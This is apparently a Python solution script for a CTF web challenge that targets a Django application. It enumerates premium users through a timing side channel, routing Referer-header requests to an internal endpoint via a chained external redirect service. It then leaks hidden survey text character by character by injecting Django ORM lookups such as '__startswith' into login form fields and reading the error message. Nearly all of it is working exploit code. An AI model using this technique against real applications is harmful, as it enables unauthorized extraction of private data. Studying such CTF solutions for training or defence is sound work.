import requests
import re
import json
import time
import string
from tqdm import tqdm
import itertools

CHALL_URL = "http://127.0.0.1:8137"
# CHALL_URL = "http://ctf.arkavidia.com:8137"

REDIR_URL = "http://308.r3dir.me/--to/?url=http://308.r3dir.me/--to/?url=" + CHALL_URL



def send_with_csrf_token(session, url, data):
    r = session.get(url)
    data['csrfmiddlewaretoken'] = re.findall(r'name="csrfmiddlewaretoken"\s+value="([^"]+)"', r.text)
    return session.post(url, data=data)



def enumerate_premium_user(user_count: int):
    premium_ids = []

    for user_id in tqdm(range(1, user_count + 1)):
        start = time.time()
        r = session.get(CHALL_URL, headers={"Referer": REDIR_URL + f"/api/status?id={user_id}"})
        t = time.time() - start
        premium_ids.append((t, user_id))
    
    premium_ids.sort()
    premium_ids = [user_id for _, user_id in premium_ids[-3:]]
    premium_ids.sort()

    return premium_ids



def leak_by_error(session, user_id: int, model_path: str, extra_prefix: str = None):

    chars = string.ascii_lowercase + string.punctuation + ' ' + string.digits

    prefix_guess_size = 1
    correct_prefix = []

    done = False
    while not done:

        for prefix in itertools.permutations(chars, prefix_guess_size):

            payload = "".join(prefix) 
            if extra_prefix:
                payload = extra_prefix + payload
            print(f"   Trying prefix: '{payload}'")

            r = send_with_csrf_token(session, CHALL_URL + '/login', {"id": user_id, model_path + "__startswith": payload})

            if "Invalid username or password" in r.text:
                print(f"   Found correct prefix: '{payload}'")
                correct_prefix.append(payload)
                if len(correct_prefix) == prefix_guess_size:
                    done = True
                    break

        prefix_guess_size += 1


    for prefix in correct_prefix:
        leak = prefix
        done = False

        print(f"   Leaking content...")
        while not done:

            for c in chars:
                r = send_with_csrf_token(session, CHALL_URL + '/login', {"id": user_id, model_path + "__startswith": leak + c})

                if "Invalid username or password" in r.text:
                    leak += c
                    print(f"      Found ==> '{leak}'")

                    r = send_with_csrf_token(session, CHALL_URL + '/login', {"id": user_id, model_path + "__iexact": leak})
                    if "Invalid username or password" in r.text:
                        done = True
                        break
    
    return leak
    
    
        
if __name__ == "__main__":

    with requests.Session() as session:

        premium_ids = enumerate_premium_user(30)
        print(f"Found ID of premium users: {premium_ids}")
        
        secrets = []

        for user_id in premium_ids[:2]:
            print(f'\nLeaking Premium user (user_id = {user_id})')
            secrets.append(leak_by_error(session, user_id=user_id, model_path='profile__surveys__question'))
        
        print(f'\nLeaking Premium user (user_id = {premium_ids[2]})')
        secrets.append(leak_by_error(session, user_id=premium_ids[2], model_path='profile__surveys__choices__text'))

        print(f"\nLeaked secret messages:")
        for secret in secrets:
            print(secret)




        